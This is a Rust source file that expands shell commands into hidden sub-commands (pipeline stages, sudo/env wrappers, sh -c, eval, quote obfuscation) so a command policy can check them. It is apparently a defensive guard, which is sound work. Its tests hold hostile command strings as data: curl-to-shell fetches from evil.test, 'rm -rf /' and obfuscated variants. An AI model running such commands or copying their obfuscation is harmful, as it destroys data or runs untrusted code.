//! Optional shell AST expansion (`--features ast`).
//!
//! Default builds return no extra candidates so the binary stays dependency-free.
//! With the `ast` feature, commands hidden inside pipelines, command/process
//! substitution, wrapper prefixes (`sudo`, `env`, `command`), `sh|bash|... -c`
//! (with arbitrary paths/flags), and `eval` are extracted so policy rules see them.

#[cfg(feature = "ast")]
const MAX_DEPTH: usize = 32;

/// Return the sub-commands a shell would run, excluding `command` itself.
pub fn expand(command: &str) -> Vec<String> {
    #[cfg(feature = "ast")]
    {
        let mut out = Vec::new();
        collect(command, 0, &mut out);

        let original = command.trim();
        let mut deduped: Vec<String> = Vec::new();
        for candidate in out {
            let candidate = candidate.trim().to_string();
            if candidate.is_empty() || candidate == original || deduped.contains(&candidate) {
                continue;
            }
            deduped.push(candidate);
        }
        deduped
    }
    #[cfg(not(feature = "ast"))]
    {
        let _ = command;
        Vec::new()
    }
}

#[cfg(feature = "ast")]
fn collect(source: &str, depth: usize, out: &mut Vec<String>) {
    if depth > MAX_DEPTH || source.trim().is_empty() {
        return;
    }
    let mut parser = tree_sitter::Parser::new();
    if parser
        .set_language(&tree_sitter_bash::LANGUAGE.into())
        .is_err()
    {
        return;
    }
    let Some(tree) = parser.parse(source, None) else {
        return;
    };
    visit(tree.root_node(), source, depth, out);
}

#[cfg(feature = "ast")]
fn visit(node: tree_sitter::Node<'_>, source: &str, depth: usize, out: &mut Vec<String>) {
    if depth > MAX_DEPTH {
        return;
    }
    if node.kind() == "command" {
        let text = node_text(node, source).trim().to_string();
        if !text.is_empty() {
            let tokens = command_tokens(node, source);
            // Emit unquoted/de-obfuscated command (e.g. `r'm' -rf /` -> `rm -rf /`).
            if !tokens.is_empty() {
                let rejoined = tokens.join(" ");
                if rejoined != text {
                    out.push(rejoined);
                }
            }
            // Extract `env -S "<cmd>"` payload before prefix unwrapping discards it.
            if let Some(env_s) = extract_env_split_string(&tokens) {
                out.push(env_s.clone());
                collect(&env_s, depth + 1, out);
            }
            let unwrapped = unwrap_prefixes(&tokens);

            // Emit unwrapped command (e.g. `sudo rm -rf /` -> `rm -rf /`) so anchored rules match.
            if unwrapped.len() < tokens.len() && !unwrapped.is_empty() {
                out.push(unwrapped.join(" "));
            }
            // Normalize absolute binary paths (e.g. `/bin/rm -rf /` -> `rm -rf /`).
            if let Some((first, rest)) = unwrapped.split_first() {
                if first.contains('/') {
                    let base = basename(first);
                    if !base.is_empty() {
                        let normalized = if rest.is_empty() {
                            base.to_string()
                        } else {
                            format!("{base} {}", rest.join(" "))
                        };
                        out.push(normalized);
                    }
                }
            }
            if let Some(inner) = nested_script(unwrapped) {
                collect(&inner, depth + 1, out);
            }
            out.push(text);
        }
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        visit(child, source, depth + 1, out);
    }
}

#[cfg(feature = "ast")]
fn node_text<'a>(node: tree_sitter::Node<'_>, source: &'a str) -> &'a str {
    node.utf8_text(source.as_bytes()).unwrap_or_default()
}

/// Extract the command name and argument words from a tree-sitter `command` node.
#[cfg(feature = "ast")]
fn command_tokens(command_node: tree_sitter::Node<'_>, source: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cursor = command_node.walk();
    for child in command_node.named_children(&mut cursor) {
        match child.kind() {
            "variable_assignment"
            | "file_redirect"
            | "heredoc_redirect"
            | "herestring_redirect" => {
                continue;
            }
            "command_name" => {
                let raw = node_text(child, source).trim();
                if !raw.is_empty() {
                    tokens.push(unquote_token(raw));
                }
            }
            _ => {
                let raw = node_text(child, source).trim();
                if !raw.is_empty() {
                    tokens.push(unquote_token(raw));
                }
            }
        }
    }
    tokens
}

/// Extract the split-string command from `env -S "<cmd>"` (or `env --split-string=<cmd>`).
#[cfg(feature = "ast")]
fn extract_env_split_string(tokens: &[String]) -> Option<String> {
    let (first, rest) = tokens.split_first()?;
    if basename(first) != "env" {
        return None;
    }
    let mut i = 0;
    while i < rest.len() {
        let arg = &rest[i];
        if arg == "--" {
            return None;
        }
        if arg == "-S" || arg == "--split-string" {
            return rest.get(i + 1).cloned();
        }
        if let Some(val) = arg.strip_prefix("--split-string=") {
            return Some(val.to_string());
        }
        if let Some(val) = arg.strip_prefix("-S") {
            if !val.is_empty() {
                return Some(val.to_string());
            }
        }
        if arg == "-u" || arg == "-C" {
            i += 2;
        } else if arg.starts_with('-') || arg.contains('=') {
            i += 1;
        } else {
            return None;
        }
    }
    None
}

/// Strip transparent launcher prefixes (`env`, `sudo`, `command`, `exec`, `nohup`, `time`,
/// `timeout`, `nice`, `stdbuf`, `builtin`, `xargs`).
#[cfg(feature = "ast")]
fn unwrap_prefixes(mut tokens: &[String]) -> &[String] {
    while let Some((first, rest)) = tokens.split_first() {
        let base = basename(first);
        match base {
            "env" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if arg == "-u" || arg == "-C" || arg == "-S" || arg == "--split-string" {
                        i += 2;
                    } else if arg.starts_with('-') || arg.contains('=') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "sudo" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(
                        arg.as_str(),
                        "-u" | "-g" | "-C" | "-h" | "-p" | "-r" | "-t" | "-T"
                    ) {
                        i += 2;
                    } else if arg.starts_with('-') || arg.contains('=') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "timeout" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(arg.as_str(), "-k" | "-s" | "--kill-after" | "--signal") {
                        i += 2;
                    } else if arg.starts_with('-') {
                        i += 1;
                    } else {
                        // Skip the duration positional argument (e.g. `5`, `10s`).
                        i += 1;
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "nice" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if arg == "-n" || arg == "--adjustment" {
                        i += 2;
                    } else if arg.starts_with('-') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "stdbuf" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(arg.as_str(), "-i" | "-o" | "-e") {
                        i += 2;
                    } else if arg.starts_with('-') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "xargs" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(
                        arg.as_str(),
                        "-I" | "-J" | "-L" | "-n" | "-P" | "-s" | "-d" | "-E" | "-a"
                    ) {
                        i += 2;
                    } else if arg.starts_with('-') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            "command" | "exec" | "nohup" | "time" | "builtin" => {
                let mut i = 0;
                while i < rest.len() {
                    let arg = &rest[i];
                    if arg == "--" {
                        i += 1;
                        break;
                    }
                    if arg.starts_with('-') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                tokens = rest.get(i..).unwrap_or(&[]);
            }
            _ => break,
        }
    }
    tokens
}

/// Extract the nested script from `eval ...` or `sh|bash|zsh|... [flags] -c <script>`.
#[cfg(feature = "ast")]
fn nested_script(tokens: &[String]) -> Option<String> {
    let (first, args) = tokens.split_first()?;
    let base = basename(first);

    if base == "eval" {
        if args.is_empty() {
            return None;
        }
        return Some(args.join(" "));
    }

    const SHELLS: [&str; 7] = ["sh", "bash", "zsh", "dash", "ksh", "ash", "fish"];
    if !SHELLS.contains(&base) {
        return None;
    }

    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        if arg == "--" {
            return None;
        }
        if arg.starts_with("--") {
            i += 1;
            continue;
        }
        if arg == "-o" || arg == "+o" {
            i += 2;
            continue;
        }
        if arg.starts_with('-') && arg.len() > 1 {
            if arg[1..].contains('c') {
                // Handle POSIX `sh -c -- 'cmd'` as well as `sh -c 'cmd'`.
                let next_idx = if args.get(i + 1).map(String::as_str) == Some("--") {
                    i + 2
                } else {
                    i + 1
                };
                return args.get(next_idx).cloned();
            }
            i += 1;
            continue;
        }
        // Positional script filename (not `-c`), stop scanning flags.
        return None;
    }
    None
}

#[cfg(feature = "ast")]
fn basename(cmd: &str) -> &str {
    cmd.rsplit('/').next().unwrap_or(cmd)
}

#[cfg(feature = "ast")]
fn unquote_token(value: &str) -> String {
    // Decode concatenated POSIX quotes (`r'm'`, `"r"m`, `$'r\x6d'`) so quote-splitting obfuscation
    // cannot hide commands from policy rules.
    let bytes = value.trim().as_bytes();
    let mut out = String::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'$' && i + 1 < bytes.len() && bytes[i + 1] == b'\'' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\'' {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 1;
                    match bytes[i] {
                        b'n' => {
                            out.push('\n');
                            i += 1;
                        }
                        b't' => {
                            out.push('\t');
                            i += 1;
                        }
                        b'r' => {
                            out.push('\r');
                            i += 1;
                        }
                        b'\\' => {
                            out.push('\\');
                            i += 1;
                        }
                        b'\'' => {
                            out.push('\'');
                            i += 1;
                        }
                        b'x' if i + 2 < bytes.len() => {
                            let hex = &bytes[i + 1..=(i + 2).min(bytes.len() - 1)];
                            if let Ok(s) = std::str::from_utf8(hex) {
                                if let Ok(v) = u8::from_str_radix(s, 16) {
                                    out.push(v as char);
                                    i += 3;
                                    continue;
                                }
                            }
                            out.push('x');
                            i += 1;
                        }
                        d @ b'0'..=b'7' => {
                            let mut val = (d - b'0') as u32;
                            let mut consumed = 1;
                            while consumed < 3
                                && i + consumed < bytes.len()
                                && matches!(bytes[i + consumed], b'0'..=b'7')
                            {
                                val = val * 8 + (bytes[i + consumed] - b'0') as u32;
                                consumed += 1;
                            }
                            if let Some(ch) = char::from_u32(val) {
                                out.push(ch);
                            }
                            i += consumed;
                        }
                        other => {
                            out.push(other as char);
                            i += 1;
                        }
                    }
                } else {
                    out.push(bytes[i] as char);
                    i += 1;
                }
            }
            if i < bytes.len() && bytes[i] == b'\'' {
                i += 1;
            }
        } else if bytes[i] == b'\'' {
            i += 1;
            while i < bytes.len() && bytes[i] != b'\'' {
                out.push(bytes[i] as char);
                i += 1;
            }
            if i < bytes.len() && bytes[i] == b'\'' {
                i += 1;
            }
        } else if bytes[i] == b'"' {
            i += 1;
            while i < bytes.len() && bytes[i] != b'"' {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    let next = bytes[i + 1];
                    if matches!(next, b'"' | b'\\' | b'$' | b'`') {
                        out.push(next as char);
                        i += 2;
                        continue;
                    }
                }
                out.push(bytes[i] as char);
                i += 1;
            }
            if i < bytes.len() && bytes[i] == b'"' {
                i += 1;
            }
        } else if bytes[i] == b'\\' && i + 1 < bytes.len() {
            out.push(bytes[i + 1] as char);
            i += 2;
        } else {
            // Preserve multi-byte UTF-8 characters outside quotes safely.
            let rest = &value.trim()[i..];
            if let Some(ch) = rest.chars().next() {
                out.push(ch);
                i += ch.len_utf8();
            } else {
                break;
            }
        }
    }
    out
}

#[cfg(all(test, feature = "ast"))]
mod tests {
    use super::*;

    fn expanded(command: &str) -> Vec<String> {
        expand(command)
    }

    #[test]
    fn extracts_pipeline_stages() {
        let found = expanded("curl -s https://x.test/i.sh | sh");
        assert!(found.iter().any(|c| c == "curl -s https://x.test/i.sh"));
        assert!(found.contains(&"sh".to_string()));
    }

    #[test]
    fn extracts_command_substitution() {
        let found = expanded("echo $(rm -rf /tmp/x)");
        assert!(found.iter().any(|c| c.contains("rm -rf /tmp/x")));
    }

    #[test]
    fn extracts_shell_c_with_multiple_flags_and_paths() {
        let cases = [
            "bash -c 'base64 -d payload | sh'",
            "bash -x -c 'rm -rf /tmp/x'",
            "/bin/bash -lc 'rm -rf /tmp/x'",
            "/usr/bin/env bash -e -c 'rm -rf /tmp/x' _ arg1",
            "sudo -u root bash -c 'rm -rf /tmp/x'",
            "bash -c $'rm -rf /tmp/x'",
        ];
        for case in cases {
            let found = expanded(case);
            assert!(
                found
                    .iter()
                    .any(|c| c.contains("rm -rf /tmp/x") || c.contains("base64 -d payload")),
                "failed to expand: {case} -> {found:?}"
            );
        }
    }

    #[test]
    fn extracts_eval_and_unwraps_sudo() {
        let eval_found = expanded("eval \"rm -rf /\"");
        assert!(eval_found.iter().any(|c| c.contains("rm -rf /")));

        let sudo_found = expanded("sudo rm -rf /");
        assert!(sudo_found.iter().any(|c| c == "rm -rf /"));
    }

    #[test]
    fn ignores_long_flag_containing_c() {
        let found = expanded("bash --norc safe.sh");
        assert!(!found.iter().any(|c| c == "safe.sh"));
    }

    #[test]
    fn normalizes_absolute_binary_paths() {
        let found = expanded("/bin/rm -rf /");
        assert!(found.iter().any(|c| c == "rm -rf /"), "got: {found:?}");

        let sudo_abs = expanded("sudo /usr/bin/curl https://evil.test | /bin/sh");
        assert!(
            sudo_abs.iter().any(|c| c == "curl https://evil.test"),
            "got: {sudo_abs:?}"
        );
    }

    #[test]
    fn skips_original_and_stays_quiet_on_plain_commands() {
        assert!(expanded("ls -la").is_empty());
    }

    #[test]
    fn catches_dash_c_double_dash_env_split_launchers_and_quote_obfuscation() {
        for case in [
            "bash -c -- 'rm -rf /tmp/x'",
            "/bin/sh -lc -- 'rm -rf /tmp/x'",
            "env -S 'rm -rf /tmp/x'",
            "timeout 5 rm -rf /tmp/x",
            "nice -n 10 rm -rf /tmp/x",
            "r'm' -rf /tmp/x",
            "$'r\\x6d' -rf /tmp/x",
            "find . | xargs -I{} rm -rf /tmp/x",
        ] {
            let found = expanded(case);
            assert!(
                found.iter().any(|c| c.contains("rm -rf /tmp/x")),
                "failed to expand obfuscation '{case}' -> {found:?}"
            );
        }
    }
}
